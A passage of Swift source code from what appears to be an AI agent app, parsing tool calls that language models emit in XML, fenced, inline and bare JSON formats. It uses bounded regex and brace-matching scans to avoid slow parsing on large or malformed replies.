            .replacingOccurrences(of: ":None", with: ":null")

        // If arguments is a stringified JSON object, leave it — tryStandardJSON handles both.

        // Ensure outer braces
        if !s.hasPrefix("{"), let brace = s.firstIndex(of: "{") {
            s = String(s[brace...])
        }
        if !s.hasSuffix("}"), let brace = s.lastIndex(of: "}") {
            s = String(s[...brace])
        }

        return s.trimmingCharacters(in: .whitespacesAndNewlines)
    }

    /// ```json ... ``` or unlabeled fences that contain tool-shaped JSON.
    private static func extractGenericFencedJSON(from text: String) -> [String] {
        var blocks: [String] = []
        let pattern = #"```(?:json|JSON|javascript|js)?\s*\n([\s\S]*?)```"#
        guard let regex = cachedRegexOpt(pattern: pattern) else { return [] }
        let matches = regex.matches(in: text, range: NSRange(text.startIndex..., in: text))
        for match in matches {
            guard match.numberOfRanges >= 2,
                  let r = Range(match.range(at: 1), in: text) else { continue }
            let body = String(text[r]).trimmingCharacters(in: .whitespacesAndNewlines)
            if body.contains("\"tool\"") || (body.contains("\"name\"") && body.contains("\"arguments\""))
                || body.contains("\"tool_name\"") || body.contains("\"function\"") {
                // May contain multiple objects — deep scan
                if body.hasPrefix("{") {
                    blocks.append(contentsOf: deepScanJSONObjects(in: body))
                    if blocks.isEmpty { blocks.append(body) }
                } else {
                    blocks.append(contentsOf: deepScanJSONObjects(in: body))
                }
            }
        }
        return blocks
    }

    /// Scan every `{` and extract balanced JSON objects that look like tool calls.
    /// Work is bounded by `scanBudget` characters in total (round 9): every `{` that never closes used to walk to the end
    /// of the text, so a reply of thousands of `{"tool"` took seconds on every parse (and parse runs on each streamed chunk).
    static let scanBudget = 2_000_000
    private static func deepScanJSONObjects(in text: String) -> [String] {
        var results: [String] = []
        var i = text.startIndex
        var budget = scanBudget
        while i < text.endIndex {
            if budget <= 0 { break }
            budget -= 1
            if text[i] == "{" {
                if let end = balancedObjectEnd(in: text, from: i, budget: &budget) {
                    let chunk = String(text[i..<end])
                    if looksLikeToolJSON(chunk) {
                        results.append(chunk)
                    }
                    i = end
                    continue
                }
            }
            i = text.index(after: i)
        }
        return results
    }

    private static func looksLikeToolJSON(_ s: String) -> Bool {
        // Must mention a tool identity key
        let hasTool = s.range(of: #""tool"\s*:\s*""#, options: .regularExpression) != nil
            || s.range(of: #""tool_name"\s*:\s*""#, options: .regularExpression) != nil
            || s.range(of: #""function"\s*:\s*""#, options: .regularExpression) != nil
            || (s.range(of: #""name"\s*:\s*""#, options: .regularExpression) != nil
                && (s.contains("\"arguments\"") || s.contains("\"parameters\"") || s.contains("\"input\"")))
        return hasTool
    }

    private static func balancedObjectEnd(in text: String, from start: String.Index, budget: inout Int) -> String.Index? {
        var depth = 0
        var inString = false
        var escaped = false
        for i in text[start...].indices {
            budget -= 1
            if budget <= 0 { return nil }
            let c = text[i]
            if inString {
                if escaped { escaped = false; continue }
                if c == "\\" { escaped = true; continue }
                if c == "\"" { inString = false }
                continue
            }
            if c == "\"" { inString = true; continue }
            if c == "{" { depth += 1 }
            else if c == "}" {
                depth -= 1
                if depth == 0 { return text.index(after: i) }
            }
        }
        return nil
    }

    // MARK: - Block Extraction Strategy 0: XML formats

    /// Extract tool calls from all supported XML formats:
    ///
    /// 0a. Anthropic/Claude <function_calls><invoke name="tool"> format
    ///     <function_calls><invoke name="read_file"><parameter name="path">foo.swift</parameter></invoke></function_calls>
    ///
    /// 0b. <tool_call>JSON</tool_call> (Hermes / Functionary style)
    ///     <tool_call>{"name": "read_file", "arguments": {"path": "foo.swift"}}</tool_call>
    ///     <tool_call>{"tool": "read_file", "path": "foo.swift"}</tool_call>
    ///
    /// 0c. Simple element XML — outer tag is the tool name, child tags are parameters
    ///     <read_file><path>foo.swift</path></read_file>
    private static func extractXMLToolCalls(from text: String) -> [ToolCall] {
        var calls: [ToolCall] = []

        // --- 0a: <invoke name="tool_name">...</invoke> (Anthropic/Claude format) ---
        if text.contains("<invoke") {
            let invokePattern = #"<invoke\s+name="([^"]+)">([\s\S]*?)</invoke>"#
            do {
                let matches = boundedMatches(invokePattern, close: "</invoke>", in: text)
                for match in matches {
                    guard match.numberOfRanges >= 3,
                          let nameRange = Range(match.range(at: 1), in: text),
                          let bodyRange = Range(match.range(at: 2), in: text) else { continue }

                    let rawToolName = String(text[nameRange])
                    let body = String(text[bodyRange])
                    guard let toolName = resolveToolName(rawToolName) else { continue }

                    var params: [String: String] = [:]
                    let paramPattern = #"<parameter\s+name="([^"]+)">([\s\S]*?)</parameter>"#
                    do {
                        let paramMatches = boundedMatches(paramPattern, close: "</parameter>", in: body)
                        for pm in paramMatches {
                            if pm.numberOfRanges >= 3,
                               let keyRange = Range(pm.range(at: 1), in: body),
                               let valRange = Range(pm.range(at: 2), in: body) {
                                params[String(body[keyRange])] = String(body[valRange])
                            }
                        }
                    }

                    let normalizedParams = normalizeParameters(params, forTool: toolName)
                    var call = ToolCall(tool: toolName, parameters: normalizedParams)
                    if let fullRange = Range(match.range, in: text) {
                        call.rawJSON = String(text[fullRange])
                    }
                    calls.append(call)
                }
            }
        }

        // --- 0b: <tool_call>JSON</tool_call> (Hermes / Functionary style) ---
        if calls.isEmpty && text.contains("<tool_call>") {
            let toolCallPattern = #"<tool_call>([\s\S]*?)</tool_call>"#
            do {
                let matches = boundedMatches(toolCallPattern, close: "</tool_call>", in: text)
                for match in matches {
                    guard match.numberOfRanges >= 2,
                          let bodyRange = Range(match.range(at: 1), in: text) else { continue }
                    let body = String(text[bodyRange]).trimmingCharacters(in: .whitespacesAndNewlines)
                    // Try to parse JSON from inside the tag — supports both
                    //   {"name": "tool", "arguments": {...}}  and
                    //   {"tool": "tool", "param": "value", ...}
                    if let call = parseToolCallXMLJSON(body) {
                        calls.append(call)
                    }
                }
            }
        }

        // --- 0c: <TOOL_NAME><param>value</param></TOOL_NAME> (simple element XML) ---
        // Only triggers when tool name directly matches a known tool — avoids false positives on
        // arbitrary HTML or Markdown content that happens to contain XML-like tags.
        if calls.isEmpty {
            calls = extractSimpleElementXMLCalls(from: text)
        }

        return calls
    }

    /// Parse a JSON string found inside a <tool_call> XML element.
    /// Handles both {"name": "tool", "arguments": {...}} and {"tool": "tool", ...} formats.
    private static func parseToolCallXMLJSON(_ body: String) -> ToolCall? {
        guard let data = body.data(using: .utf8),
              let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any] else { return nil }

        // Format 1: {"name": "tool_name", "arguments": {key: value, ...}}
        if let rawName = json["name"] as? String,
           let toolName = resolveToolName(rawName) {
            var params: [String: String] = [:]
            if let args = json["arguments"] as? [String: Any] {
                for (k, v) in args { params[k] = "\(v)" }
            } else {
                // No "arguments" key — flatten remaining keys as params
                for (k, v) in json where k != "name" { params[k] = "\(v)" }
            }
            let (finalTool, finalParams) = applyCommandRouting(resolvedTool: toolName, rawName: rawName, params: params)
            var call = ToolCall(tool: finalTool, parameters: finalParams)
            call.rawJSON = body
            return call
        }

        // Format 2: {"tool": "tool_name", param: value, ...} (Ari's native bare JSON wrapped in XML)
        if let rawName = (json["tool"] as? String),
           let toolName = resolveToolName(rawName) {
            var params: [String: String] = [:]
            for (k, v) in json where k != "tool" { params[k] = "\(v)" }
            let (finalTool, finalParams) = applyCommandRouting(resolvedTool: toolName, rawName: rawName, params: params)
            var call = ToolCall(tool: finalTool, parameters: finalParams)
            call.rawJSON = body
            return call
        }

        return nil
    }

    // MARK: - Bounded XML scanning (round 10)
    //
    // `<x>[\s\S]*?</x>` is quadratic when the closing tag is missing: every opening tag scans to the end of the text, and
    // the parser runs on each streamed chunk (50 KB of `<bash>` took 3 s, 200 KB took 54 s). Running the pattern only on the
    // text up to the LAST closing tag guarantees every opening tag in it has a closing tag after it, so each match ends at
    // its first close and the scan is linear. Names that have no closing tag at all are not scanned.

    /// The text up to and including the last `close`, or nil when `close` does not occur.
    private static func upToLastClose(_ text: String, _ close: String) -> Range<String.Index>? {
        guard let last = text.range(of: close, options: .backwards) else { return nil }
        return text.startIndex..<last.upperBound
    }

    /// Matches of `pattern` (a lazy `open ... close` pattern) in `text`, bounded as described above.
    static func boundedMatches(_ pattern: String, close: String, in text: String) -> [NSTextCheckingResult] {
        guard let region = upToLastClose(text, close), let regex = cachedRegexOpt(pattern: pattern) else { return [] }
        return regex.matches(in: text, range: NSRange(region, in: text))
    }

    /// `<name>body</name>` blocks of the given element names, in document order, non-overlapping.
    /// At most `maxNames` distinct names are scanned (a hostile text can name thousands).
    static func boundedElementBlocks(names: [String], in text: String, maxNames: Int = 80)
        -> [(name: String, whole: Range<String.Index>, body: Range<String.Index>)] {
        var found: [(name: String, whole: Range<String.Index>, body: Range<String.Index>)] = []
        var scanned = 0
        for name in names where text.contains("<\(name)>") {
            scanned += 1
            if scanned > maxNames { break }
            for m in boundedMatches("<\(NSRegularExpression.escapedPattern(for: name))>([\\s\\S]*?)</\(NSRegularExpression.escapedPattern(for: name))>", close: "</\(name)>", in: text) {
                guard let whole = Range(m.range, in: text), let body = Range(m.range(at: 1), in: text) else { continue }
                found.append((name, whole, body))
            }
        }
        found.sort { $0.whole.lowerBound < $1.whole.lowerBound }
        var out: [(name: String, whole: Range<String.Index>, body: Range<String.Index>)] = []
        for b in found {
            if let last = out.last, b.whole.lowerBound < last.whole.upperBound { continue }
            out.append(b)
        }
        return out
    }

    /// The distinct element names that occur as `<name>` in `text` (first `limit`).
    private static func openingElementNames(in text: String, limit: Int = 80) -> [String] {
        guard let re = cachedRegexOpt(pattern: "<([a-zA-Z_][a-zA-Z0-9_]*)>") else { return [] }
        var seen: [String] = []
        var set = Set<String>()
        re.enumerateMatches(in: text, range: NSRange(text.startIndex..., in: text)) { m, _, stop in
            guard let m, let r = Range(m.range(at: 1), in: text) else { return }
            let n = String(text[r])
            if set.insert(n).inserted { seen.append(n); if seen.count >= limit { stop.pointee = true } }
        }
        return seen
    }

    private static let priorityParameterNames: Set<String> = [
        "path", "path1", "path2", "file_path", "filepath", "file", "filename", "command", "cmd", "content", "contents", "text", "search", "replace",
        "old_string", "new_string", "old_str", "new_str", "pattern", "query", "url", "urls", "timeout", "start_line", "end_line", "offset", "limit",
        "line", "character", "operation", "output", "input", "format", "width", "height", "app", "key", "keys", "selector", "ref", "tab_id",
        "changes", "message", "branch", "name", "mode", "prompt", "description", "agent", "title", "items", "todos", "id", "type", "recursive",
        "include", "exclude", "glob", "regex", "case_sensitive", "context", "force", "ref_name", "new_path", "value", "expression", "script",
    ]

    /// Extract tool calls where the outer XML tag name IS the tool name and child tags are parameters.
    /// Example: <read_file><path>foo.swift</path><start_line>10</start_line></read_file>
    private static func extractSimpleElementXMLCalls(from text: String) -> [ToolCall] {
        var calls: [ToolCall] = []

        // Build a pattern that matches known tool names AND their aliases as XML elements
        // (so <str_replace>...</str_replace>, <bash>...</bash>, etc. are all handled)
        let allNames = Set(knownTools).union(Set(toolNameAliases.keys))
        let toolPattern = allNames.sorted().joined(separator: "|")
        guard !toolPattern.isEmpty else { return [] }

        for block in boundedElementBlocks(names: allNames.sorted(), in: text) {
            let toolName = block.name
            let body = String(text[block.body])

            // Extract child element tags as parameters: <param_name>value</param_name>
            var params: [String: String] = [:]
            // Round 11: a `<content>` full of HTML (80+ distinct tags) used to use up the name budget before `<path>` after it was reached, so the
            // call lost its path. The parameter names a tool really takes are scanned first; other tags fill what is left of the budget.
            let seenNames = openingElementNames(in: body, limit: 400)
            let childNames = seenNames.filter { priorityParameterNames.contains($0.lowercased()) } + seenNames.filter { !priorityParameterNames.contains($0.lowercased()) }
            for child in boundedElementBlocks(names: childNames, in: body) {
                params[child.name] = String(body[child.body])
            }

            // Require at least one parameter; naked <tool_name></tool_name> is suspicious
            guard !params.isEmpty else { continue }

            // Resolve alias (e.g. "str_replace" → "edit_file") and normalize param names
            let resolvedName = resolveToolName(toolName) ?? toolName
            let normalizedParams = normalizeParameters(params, forTool: resolvedName)
            var call = ToolCall(tool: resolvedName, parameters: normalizedParams)
            call.rawJSON = String(text[block.whole])
            calls.append(call)
        }

        return calls
    }

    // MARK: - Block Extraction Strategy 1: Fenced ```tool...```

    /// Extract raw text between ```tool and ``` markers
    private static func extractFencedToolBlocks(from text: String) -> [String] {
        var blocks: [String] = []
        let marker = "```tool"

        var searchStart = text.startIndex

        while searchStart < text.endIndex {
            // Find ```tool marker
            guard let markerRange = text.range(of: marker, range: searchStart..<text.endIndex) else {
                break
            }

            // Skip past marker and whitespace/newlines
            var blockStart = markerRange.upperBound
            while blockStart < text.endIndex && (text[blockStart].isWhitespace || text[blockStart].isNewline) {
                blockStart = text.index(after: blockStart)
            }

            guard blockStart < text.endIndex else { break }

            // Find the closing ```
            var blockEnd: String.Index?

            if let closeRange = text.range(of: "```", range: blockStart..<text.endIndex) {
                // Check this isn't another ```tool (which would start a new block)
                let afterClose = closeRange.upperBound
                if afterClose < text.endIndex && text[afterClose...].hasPrefix("tool") {
                    blockEnd = closeRange.lowerBound
                } else {
                    blockEnd = closeRange.lowerBound
                }
                searchStart = closeRange.upperBound
            } else {
                // No closing ``` found — take everything to end
                blockEnd = text.endIndex
                searchStart = text.endIndex
            }

            if let end = blockEnd {
                let content = String(text[blockStart..<end]).trimmingCharacters(in: .whitespacesAndNewlines)
                if !content.isEmpty {
                    blocks.append(content)
                }
            } else {
                break
            }
        }

        return blocks
    }

    // MARK: - Block Extraction Strategy 2: Inline `tool {...}`

    /// Extract tool calls from `tool {...}` single-backtick inline blocks.
    /// Some LLMs (e.g. Grok) use single backticks instead of triple backticks.
    private static func extractInlineToolBlocks(from text: String) -> [String] {
        var blocks: [String] = []

        // Look for `tool followed by JSON
        var searchStart = text.startIndex

        while searchStart < text.endIndex {
            // Find `tool marker (single backtick)
            guard let markerRange = text.range(of: "`tool", range: searchStart..<text.endIndex) else {
                break
            }

            // Make sure this isn't inside a triple-backtick (```tool) — skip those
            if markerRange.lowerBound > text.startIndex {
                let before = text.index(before: markerRange.lowerBound)
                if text[before] == "`" {
                    searchStart = markerRange.upperBound
                    continue
                }
            }

            // Skip "tool" keyword and whitespace
            var jsonStart = markerRange.upperBound
            while jsonStart < text.endIndex && text[jsonStart].isWhitespace {
                jsonStart = text.index(after: jsonStart)
            }

            // Expect opening brace
            guard jsonStart < text.endIndex && text[jsonStart] == "{" else {
                searchStart = markerRange.upperBound
                continue
            }

            // Find the end: scan for closing backtick, taking the last } before it
            var pos = jsonStart
            var lastBracePos: String.Index? = nil

            while pos < text.endIndex {
                let char = text[pos]
                if char == "}" {
                    lastBracePos = pos
                }
                if char == "`" {
                    break
                }
                pos = text.index(after: pos)
            }

            if let lastBrace = lastBracePos {
                let content = String(text[jsonStart...lastBrace]).trimmingCharacters(in: .whitespacesAndNewlines)
                if !content.isEmpty {
                    blocks.append(content)
                }
            }

            searchStart = pos < text.endIndex ? text.index(after: pos) : text.endIndex
        }

        return blocks
    }

    // MARK: - Block Extraction Strategy 3: Bare {"tool": "..."} JSON

    /// Find JSON objects containing a "tool" field anywhere in the text, without any markers.
    /// Uses brace-counting to find the extent of the JSON object. For content with
    /// balanced braces (most programming languages), this works correctly.
    /// Extract bare JSON objects that contain a `"tool"` (or OpenAI-style `"name"`+`"arguments"`) key.
    ///
    /// Grok and other models often put `"tool"` **last** (e.g. `{"path":"x","tool":"read_file"}`),
    /// and native tool-call merge uses sorted keys so `"tool"` is rarely first. Matching only
    /// `{"tool":…` as the object start missed those and left Activity at 0 calls.
    private static func extractBareToolJSON(from text: String) -> [String] {
        var ordered: [(range: Range<String.Index>, content: String)] = []
        // Characters the two walks (back to the opening brace, forward to the closing one) may visit in total, and how
        // many key matches are tried: each match used to cost a walk of the whole text.
        var budget = scanBudget
        let maxKeyMatches = 256

        /// Walk back from a key match to the `{` that opens this object (brace-aware, string-aware).
        func objectStart(before keyStart: String.Index) -> String.Index? {
            var depth = 0
            var i = keyStart
            var inString = false
            var escaped = false
            while i > text.startIndex {
                budget -= 1
                if budget <= 0 { return nil }
                i = text.index(before: i)
                let c = text[i]
                if inString {
                    if escaped { escaped = false; continue }
                    if c == "\\" { escaped = true; continue }
                    if c == "\"" { inString = false }
                    continue
                }
                if c == "\"" { inString = true; continue }
                if c == "}" { depth += 1; continue }
                if c == "{" {
                    if depth == 0 { return i }
                    depth -= 1
                }
            }
            return nil
        }

        /// Brace-count forward from `{` to matching `}` (string-aware).
        func objectEnd(from jsonStart: String.Index) -> String.Index? {
            var braceDepth = 0
            var inString = false
            var escaped = false
            for i in text[jsonStart...].indices {
                budget -= 1
                if budget <= 0 { return nil }
                let c = text[i]
                if inString {
                    if escaped { escaped = false; continue }
                    if c == "\\" { escaped = true; continue }
                    if c == "\"" { inString = false }
                    continue
                }
                if c == "\"" { inString = true; continue }
                if c == "{" { braceDepth += 1 }
                else if c == "}" {
                    braceDepth -= 1
                    if braceDepth == 0 {
                        return text.index(after: i)
                    }
                }
            }
            return nil
        }

        func appendObject(containing keyStart: String.Index) {
            guard let jsonStart = objectStart(before: keyStart) else { return }
            guard let jsonEnd = objectEnd(from: jsonStart) else { return }
            let range = jsonStart..<jsonEnd
            if ordered.contains(where: { $0.range.overlaps(range) || $0.range == range }) { return }
            let content = String(text[range]).trimmingCharacters(in: .whitespacesAndNewlines)
            guard !content.isEmpty else { return }
            let hasToolKey = content.contains("\"tool\"")
            let hasNameArgs = content.contains("\"name\"") && content.contains("\"arguments\"")
            guard hasToolKey || hasNameArgs else { return }
            // Prefer objects that actually look like tool calls (have a string tool/name value)
            guard content.contains("\"tool\"") || content.range(of: #""name"\s*:\s*"[^"]+""#, options: .regularExpression) != nil else {
                return
            }
            ordered.append((range, content))
        }

        // 1) "tool": "name"  anywhere in an object (tool-first OR tool-last)
        if let toolKeyRegex = cachedRegexOpt(pattern: #""tool"\s*:\s*""#) {
            let matches = toolKeyRegex.matches(in: text, range: NSRange(text.startIndex..., in: text)).prefix(maxKeyMatches)
            for match in matches {
                guard let r = Range(match.range, in: text) else { continue }
                appendObject(containing: r.lowerBound)
            }
        }

        // 2) OpenAI-style {"name":"…","arguments":{…}}
        if let nameRegex = cachedRegexOpt(pattern: #""name"\s*:\s*""#) {
            let matches = nameRegex.matches(in: text, range: NSRange(text.startIndex..., in: text)).prefix(maxKeyMatches)
            for match in matches {
                guard let r = Range(match.range, in: text) else { continue }
                appendObject(containing: r.lowerBound)
            }
        }

        return ordered.sorted { $0.range.lowerBound < $1.range.lowerBound }.map(\.content)
    }

    // MARK: - Block Parsing

    /// Parse a tool block into a ToolCall, using multiple strategies
    private static func parseToolBlock(_ block: String) -> ToolCall? {
        // Strategy 1: Standard JSON parse (works for simple, well-formed tool calls)
        if let call = tryStandardJSON(block) {
            return call
        }

        // Strategy 2: Regex-based field extraction (handles malformed JSON from LLMs)
        if let call = tryRegexExtraction(block) {
            return call
        }

        return nil
    }

    /// Strategy 1: Standard JSONSerialization (with flexible key names)
    private static func tryStandardJSON(_ block: String) -> ToolCall? {
        guard let data = block.data(using: .utf8),
              let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any] else {
            return nil
        }

        // Formats:
        //   A. {"tool": "name", ...params...}                         (Ari / tool-last OK)
        //   B. {"name": "name", "arguments"|"parameters"|"input": {…}} (OpenAI-style)
        //   C. {"tool_name"|"function": "name", ...params...}
        //   D. {"function": {"name": "…", "arguments": {…}}}          (nested OpenAI)
        let rawTool: String
        var params: [String: String] = [:]
        let identityKeys: Set<String> = ["tool", "tool_name", "function", "name", "type"]

        func flattenValue(_ value: Any) -> String? {
            if let s = value as? String { return s }
            if let b = value as? Bool { return b ? "true" : "false" }
            if let i = value as? Int { return String(i) }
            if let d = value as? Double { return String(d) }
            if let n = value as? NSNumber { return n.stringValue }
            if JSONSerialization.isValidJSONObject(value),
               let d2 = try? JSONSerialization.data(withJSONObject: value),
               let str = String(data: d2, encoding: .utf8) {
                return str
            }
            return String(describing: value)
        }

        func absorbParams(from dict: [String: Any], excluding: Set<String>) {
            for (key, value) in dict where !excluding.contains(key) {
                if let s = flattenValue(value) { params[key] = s }
            }
        }

        if let t = json["tool"] as? String {
            rawTool = t
            absorbParams(from: json, excluding: identityKeys)
        } else if let t = json["tool_name"] as? String {
            rawTool = t
            absorbParams(from: json, excluding: identityKeys)
        } else if let t = json["function"] as? String {
            rawTool = t
            absorbParams(from: json, excluding: identityKeys)
        } else if let fn = json["function"] as? [String: Any],
                  let t = fn["name"] as? String {
            rawTool = t
            if let args = fn["arguments"] as? [String: Any] {
                absorbParams(from: args, excluding: [])
            } else if let argsStr = fn["arguments"] as? String,
                      let data = argsStr.data(using: .utf8),
                      let args = try? JSONSerialization.jsonObject(with: data) as? [String: Any] {
                absorbParams(from: args, excluding: [])
            } else {
                absorbParams(from: fn, excluding: ["name", "arguments"])
            }
        } else if let n = json["name"] as? String {
            rawTool = n
            if let args = json["arguments"] as? [String: Any] {
                absorbParams(from: args, excluding: [])
            } else if let args = json["parameters"] as? [String: Any] {
                absorbParams(from: args, excluding: [])
            } else if let args = json["input"] as? [String: Any] {
                absorbParams(from: args, excluding: [])
            } else if let argsStr = json["arguments"] as? String,
                      let data = argsStr.data(using: .utf8),
                      let args = try? JSONSerialization.jsonObject(with: data) as? [String: Any] {
                absorbParams(from: args, excluding: [])
            } else {
                // Flat {"name":"read_file","path":"…"} without nested arguments
                absorbParams(from: json, excluding: identityKeys)
            }
        } else {
            return nil
        }

        // Resolve tool name: exact match → alias → fuzzy correction
        guard let resolvedTool = resolveToolName(rawTool) else { return nil }

        // Apply command-routing (for str_replace_editor etc.) and normalize param names
        let (finalTool, finalParams) = applyCommandRouting(resolvedTool: resolvedTool, rawName: rawTool, params: params)

        var call = ToolCall(tool: finalTool, parameters: finalParams)
        call.rawJSON = block
        return call
    }

    /// Strategy 2: Regex-based extraction for malformed JSON
    /// LLMs frequently emit unescaped quotes, triple-quotes, newlines etc. inside JSON string values.
    /// This extracts fields by pattern matching rather than JSON parsing.
    private static func tryRegexExtraction(_ block: String) -> ToolCall? {
        // Flexible identity: tool | tool_name | function | name (when arguments present)
        let rawTool: String? = {
            if let t = extractStringField(named: "tool", from: block) { return t }
            if let t = extractStringField(named: "tool_name", from: block) { return t }
            if let t = extractStringField(named: "function", from: block) { return t }
            if block.contains("\"arguments\"") || block.contains("\"parameters\"") || block.contains("\"input\"") {
                return extractStringField(named: "name", from: block)
            }
            return extractStringField(named: "name", from: block)
        }()
        guard let rawTool, let tool = resolveToolName(rawTool) else {
            return nil
        }

        var params: [String: String] = [:]

        switch tool {
        case "read_file":
            if let path = extractStringField(named: "path", from: block) {
                params["path"] = path
            }
            if let startLine = extractNumericField(named: "start_line", from: block) {
                params["start_line"] = startLine
            }
            if let endLine = extractNumericField(named: "end_line", from: block) {
                params["end_line"] = endLine
            }

        case "write_file":
            if let path = extractStringField(named: "path", from: block) {
                params["path"] = path
            }
            if let content = extractContentField(from: block) {
                params["content"] = content
            }

        case "edit_file":
            if let path = extractStringField(named: "path", from: block) {
                params["path"] = path
            }
            // For edit_file, search and replace can also contain code with quotes.
            // Try canonical names first, then all common aliases.
            if let search = extractFieldBetween(named: "search", andNext: "replace", from: block) {
                params["search"] = search
            } else if let search = extractFieldBetween(named: "old_str", andNext: "new_str", from: block) {
                params["search"] = search
            } else if let search = extractFieldBetween(named: "search_string", andNext: "replace_string", from: block) {
                params["search"] = search
            }
            if let replace = extractLastStringField(named: "replace", from: block) {
                params["replace"] = replace
            } else if let replace = extractLastStringField(named: "new_str", from: block) {
                params["replace"] = replace
            } else if let replace = extractLastStringField(named: "replace_string", from: block) {
                params["replace"] = replace
            }

        case "list_files":
            if let path = extractStringField(named: "path", from: block) {
                params["path"] = path
            }
            if let recursive = extractStringField(named: "recursive", from: block) {
                params["recursive"] = recursive
            }

        case "run_command":
            if let command = extractStringField(named: "command", from: block) {
                params["command"] = command
            }
            if let timeout = extractStringField(named: "timeout", from: block) {
                params["timeout"] = timeout
            }

        case "web_search":
            if let query = extractStringField(named: "query", from: block) {
                params["query"] = query
            }

        case "web_fetch":
            if let url = extractStringField(named: "url", from: block) {
                params["url"] = url
            }
            if let selector = extractStringField(named: "selector", from: block) {
                params["selector"] = selector
            }

        case "undo_edit":
            if let path = extractStringField(named: "path", from: block) {
                params["path"] = path
            }
            // path is optional for undo_edit

        case "multiedit":
            if let path = extractStringField(named: "path", from: block) {
                params["path"] = path
            }
            // Extract "edits" array using bracket-matching (same as patch "changes")
            params.merge(extractJSONArrayField(named: "edits", from: block)) { _, new in new }

        case "glob":
            if let pattern = extractStringField(named: "pattern", from: block) {
                params["pattern"] = pattern
            }
            if let path = extractStringField(named: "path", from: block) {
                params["path"] = path
            }

        case "todoread":
            break // No parameters needed

        case "todowrite":
            // Extract "todos" array using bracket-matching
            params.merge(extractJSONArrayField(named: "todos", from: block)) { _, new in new }

        case "patch":
            // The "changes" field is a JSON array — extract it raw for the executor to parse
            params.merge(extractJSONArrayField(named: "changes", from: block)) { _, new in new }

        default:
            // Try to extract all simple string fields
            let fieldPattern = #""(\w+)"\s*:\s*"([^"]*?)""#
            if let regex = cachedRegexOpt(pattern: fieldPattern) {
                let matches = regex.matches(in: block, range: NSRange(block.startIndex..., in: block))
                for match in matches {
                    if match.numberOfRanges >= 3,
                       let keyRange = Range(match.range(at: 1), in: block),
                       let valRange = Range(match.range(at: 2), in: block) {
                        let key = String(block[keyRange])
                        let val = String(block[valRange])
                        if key != "tool" { params[key] = val }
                    }
                }
            }
        }

        guard !params.isEmpty || ["list_files", "todoread"].contains(tool) else { return nil }

        var call = ToolCall(tool: tool, parameters: params)
        call.rawJSON = block
        return call
    }

    // MARK: - Field Extraction Helpers

    /// Extract a JSON array field by bracket-matching, returning it as a serialized string.
    /// e.g., "edits": [{...}, {...}] → ["edits": "[{...},{...}]"]
    private static func extractJSONArrayField(named name: String, from block: String) -> [String: String] {
        guard let fieldRange = block.range(of: "\"\(name)\""),
              let colonRange = block.range(of: ":", range: fieldRange.upperBound..<block.endIndex) else {
            return [:]
        }
        var arrayStart = colonRange.upperBound
        while arrayStart < block.endIndex && block[arrayStart].isWhitespace {
            arrayStart = block.index(after: arrayStart)
        }
        guard arrayStart < block.endIndex && block[arrayStart] == "[" else { return [:] }

        var depth = 0
        var pos = arrayStart
        var arrayEnd: String.Index?
        while pos < block.endIndex {
            if block[pos] == "[" { depth += 1 }
            else if block[pos] == "]" {
                depth -= 1
                if depth == 0 {
                    arrayEnd = block.index(after: pos)
                    break
                }
            }
            pos = block.index(after: pos)
        }
        guard let end = arrayEnd else { return [:] }
        return [name: String(block[arrayStart..<end])]
    }

    /// Extract a simple JSON string field: "name": "value" (value must not contain unescaped quotes)
    private static func extractStringField(named name: String, from text: String) -> String? {
        // Pattern: "name" : "value"  — value captured up to next unescaped "
        let pattern = #""\#(name)"\s*:\s*"((?:[^"\\]|\\.)*)""#
        guard let regex = cachedRegexOpt(pattern: pattern, options: .dotMatchesLineSeparators),
              let match = regex.firstMatch(in: text, range: NSRange(text.startIndex..., in: text)),
              match.numberOfRanges >= 2,
              let range = Range(match.range(at: 1), in: text) else {
            return nil
        }
        return String(text[range]).replacingOccurrences(of: "\\\"", with: "\"")
            .replacingOccurrences(of: "\\n", with: "\n")
            .replacingOccurrences(of: "\\t", with: "\t")
    }

    /// Extract a numeric field value (e.g., "start_line": 10) — handles both quoted and unquoted numbers
    private static func extractNumericField(named name: String, from text: String) -> String? {
        // Pattern: "name" : 123  OR  "name": "123"
        let unquotedPattern = #""\#(name)"\s*:\s*(\d+)"#
        if let regex = cachedRegexOpt(pattern: unquotedPattern),
           let match = regex.firstMatch(in: text, range: NSRange(text.startIndex..., in: text)),
           match.numberOfRanges >= 2,
           let range = Range(match.range(at: 1), in: text) {
            return String(text[range])
        }
        // Fallback: try as quoted string
        if let str = extractStringField(named: name, from: text),
           Int(str) != nil {
            return str
        }
        return nil
    }

    /// Extract the "content" field for write_file — takes everything between
    /// "content": " and the last "} in the block (handles unescaped quotes in content)
    private static func extractContentField(from block: String) -> String? {
        // Find "content": " marker
        guard let contentRange = block.range(of: #""content""#),
              let colonRange = block.range(of: ":", range: contentRange.upperBound..<block.endIndex) else {
            return nil
        }

        // Skip whitespace after colon
        var valueStart = colonRange.upperBound
        while valueStart < block.endIndex && block[valueStart].isWhitespace {
            valueStart = block.index(after: valueStart)
        }

        // Expect opening quote
        guard valueStart < block.endIndex && block[valueStart] == "\"" else { return nil }
        valueStart = block.index(after: valueStart) // skip the opening quote

        // Find the end — the content value ends with "} at the end of the block.
        // Work backwards from the end of the block to find the closing "}
        var valueEnd = block.endIndex

        // Trim trailing whitespace
        while valueEnd > valueStart {
            let prev = block.index(before: valueEnd)
            if block[prev].isWhitespace || block[prev].isNewline {
                valueEnd = prev
            } else {
                break
            }
        }

        // Expect } at the end
        if valueEnd > valueStart && block[block.index(before: valueEnd)] == "}" {
            valueEnd = block.index(before: valueEnd)
            // Trim whitespace before }
            while valueEnd > valueStart && (block[block.index(before: valueEnd)].isWhitespace || block[block.index(before: valueEnd)].isNewline) {
                valueEnd = block.index(before: valueEnd)
            }
            // Expect closing " before }
            if valueEnd > valueStart && block[block.index(before: valueEnd)] == "\"" {
                valueEnd = block.index(before: valueEnd)
            }
        }

        guard valueEnd > valueStart else { return nil }

        let content = String(block[valueStart..<valueEnd])
        // Unescape JSON string escapes
        return content
            .replacingOccurrences(of: "\\n", with: "\n")
            .replacingOccurrences(of: "\\t", with: "\t")
            .replacingOccurrences(of: "\\\"", with: "\"")
            .replacingOccurrences(of: "\\\\", with: "\\")
    }

    /// Extract a field that sits between two named fields in the JSON
    private static func extractFieldBetween(named name: String, andNext nextName: String, from block: String) -> String? {
        let startPattern = #""\#(name)"\s*:\s*""#
        let endPattern = #""\s*,\s*"\#(nextName)"\s*:"#

        guard let startRegex = cachedRegexOpt(pattern: startPattern),
